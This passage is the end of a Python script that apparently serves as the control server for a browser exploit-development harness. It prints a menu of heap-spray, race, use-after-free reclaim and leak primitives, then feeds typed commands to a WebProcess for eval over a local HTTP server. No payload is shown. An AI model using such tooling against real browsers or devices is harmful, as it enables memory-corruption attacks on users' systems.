    print("  " + C.D + "          routeLeakProof(), routeAioImageAnchor(rounds)," + C.R)
    print("  " + C.D + "          raceDce(id,preSpin), rOpen(n), rSpray(lo,hi), rFree(),"
          + " reclaimLeak(id,preSpin,lo,hi)" + C.R)
    print("  " + C.D + "          u512Open(n), u512Spray(len,lo,hi), u512Hole(start,step),"
          + " u512Status(), u512Close()  [device-confirmed normal groom; not UAF]" + C.R)
    print("  " + C.D + "stdin still works but the terminal truncates long lines - use the"
          + " page." + C.R)
    print()

    def stdin_feeder():
        # Each typed line becomes one command the WebProcess eval's. Kept as a
        # fallback; prefer the browser console, which has no line-length limit.
        try:
            for line in sys.stdin:
                line = line.rstrip("\n")
                if line != "":
                    CMDQ.put(line)
                    feed_add("cmd", line)
        except Exception:
            pass
    threading.Thread(target=stdin_feeder, daemon=True).start()

    try:
        with Server(("0.0.0.0", PORT), Handler) as httpd:
            httpd.serve_forever()
    except KeyboardInterrupt:
        print()
        print(C.YEL + "  Stopped. Log saved to %s" % LOG + C.R)
        print()
    except OSError as e:
        print(C.RED + "  Could not listen on %d: %s" % (PORT, e) + C.R)
        print(C.D + "  Port is busy - stop the other http.server first." + C.R)
        sys.exit(1)


if __name__ == "__main__":
    main()
